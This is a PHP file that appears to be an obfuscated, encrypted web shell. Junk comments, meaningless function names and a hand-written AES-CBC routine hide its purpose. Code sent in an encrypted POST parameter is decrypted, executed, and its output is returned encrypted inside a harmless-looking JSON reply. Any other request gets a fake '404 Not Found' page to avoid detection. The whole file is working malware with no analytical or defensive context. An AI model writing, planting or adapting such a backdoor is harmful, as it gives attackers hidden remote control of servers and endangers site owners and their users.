<?php
/* d2eff326f192 */
/* b3f4527905d5 */
/* 465ad162b15e */
function x1ewx($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$l32hoz='e45e329feb5d925b';
function d1u0hpr($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function hysibcg3a($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function qdrbh(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=d1u0hpr($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^hysibcg3a($s,1)^hysibcg3a($s,2)^hysibcg3a($s,3)^hysibcg3a($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function knhin($key){$tr=qdrbh();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$ni41=$w[$i-1];if($i%4==0){$ni41=array($ni41[1],$ni41[2],$ni41[3],$ni41[0]);for($j=0;$j<4;$j++){$ni41[$j]=$sb[$ni41[$j]];}$ni41[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$ni41[0],$w[$i-4][1]^$ni41[1],$w[$i-4][2]^$ni41[2],$w[$i-4][3]^$ni41[3]);}return $w;}
function nctq7c(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function n6vp3cf(&$st){for($r=1;$r<4;$r++){$ni41=array();for($c=0;$c<4;$c++){$ni41[($c+$r)%4]=$st[$r][$c];}$st[$r]=$ni41;}}
function v4se104(&$st){$tr=qdrbh();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function f9vd4(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=d1u0hpr($a0,14)^d1u0hpr($a1,11)^d1u0hpr($a2,13)^d1u0hpr($a3,9);$st[1][$c]=d1u0hpr($a0,9)^d1u0hpr($a1,14)^d1u0hpr($a2,11)^d1u0hpr($a3,13);$st[2][$c]=d1u0hpr($a0,13)^d1u0hpr($a1,9)^d1u0hpr($a2,14)^d1u0hpr($a3,11);$st[3][$c]=d1u0hpr($a0,11)^d1u0hpr($a1,13)^d1u0hpr($a2,9)^d1u0hpr($a3,14);}}
function qb2ue8mf($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}nctq7c($st,$w,10);for($rd=9;$rd>=1;$rd--){n6vp3cf($st);v4se104($st);nctq7c($st,$w,$rd);f9vd4($st);}n6vp3cf($st);v4se104($st);nctq7c($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function p1d0wj4s($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function be4ee3ur($data,$key){$w=knhin($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=qb2ue8mf($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function a6lrqyc($data){$z12yx10='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$z12yx10[($b>>4)&15].$z12yx10[$b&15];}return $out;}
function gx69b9($data,$key){$w=knhin($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=qb2ue8mf($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$mv3o2=$_POST['d'];
$gtgl=be4ee3ur(p1d0wj4s($mv3o2),$l32hoz);
$dee8i0=explode('|',$gtgl,2);
$m90x5=$dee8i0[0];
$m9k6g8=$dee8i0[1];
if(function_exists($m90x5)){
	ob_start();
	$f58pwu=$m90x5('',$m9k6g8);
	$f58pwu();
	$cs1gsve=ob_get_clean();
	$z12yx10=a6lrqyc($cs1gsve);
	$ni41=x1ewx(8).pack('N',strlen($z12yx10)).$z12yx10;
	$ni41=$ni41.x1ewx(16-(strlen($ni41)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.a6lrqyc(gx69b9($ni41,$l32hoz)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
